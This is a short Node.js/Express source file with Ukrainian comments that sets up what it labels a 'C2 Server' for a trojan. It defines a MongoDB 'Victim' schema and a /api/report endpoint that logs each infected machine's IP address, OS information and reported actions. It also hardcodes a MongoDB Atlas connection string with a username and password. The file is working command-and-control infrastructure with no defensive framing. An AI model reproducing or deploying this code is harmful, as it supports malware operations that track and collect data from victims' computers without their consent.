const dns = require('dns');
// Примушуємо Node.js використовувати DNS сервери Google
dns.setServers(['8.8.8.8', '8.8.4.4']);
const express = require('express');
const mongoose = require('mongoose');

const app = express();
app.use(express.json());

// Підключення до безкоштовної бази MongoDB Atlas
const MONGO_URI = "mongodb+srv://sasha:1234@atlascluster.nvfc8n9.mongodb.net/myDatabase?retryWrites=true&w=majority&appName=AtlasCluster";

mongoose.connect(MONGO_URI, {
    serverSelectionTimeoutMS: 5000, // Тайм-аут 5 секунд
    family: 4                       // Примусово IPv4 (допомагає при помилках DNS)
})

// Схема для збереження даних про жертву
const VictimSchema = new mongoose.Schema({
    ip: String,
    osInfo: String,
    action: String,
    timestamp: { type: Date, default: Date.now }
});
const Victim = mongoose.model('Victim', VictimSchema);

// API ендпоінт для отримання даних від трояна
app.post('/api/report', async (req, res) => {
    try {
        const newRecord = new Victim({
            ip: req.ip || req.headers['x-forwarded-for'],
            osInfo: req.body.osInfo,
            action: req.body.action
        });
        await newRecord.save();
        res.status(200).send({ status: 'success' });
    } catch (error) {
        res.status(500).send({ status: 'error' });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`C2 Server is running on port ${PORT}`);
});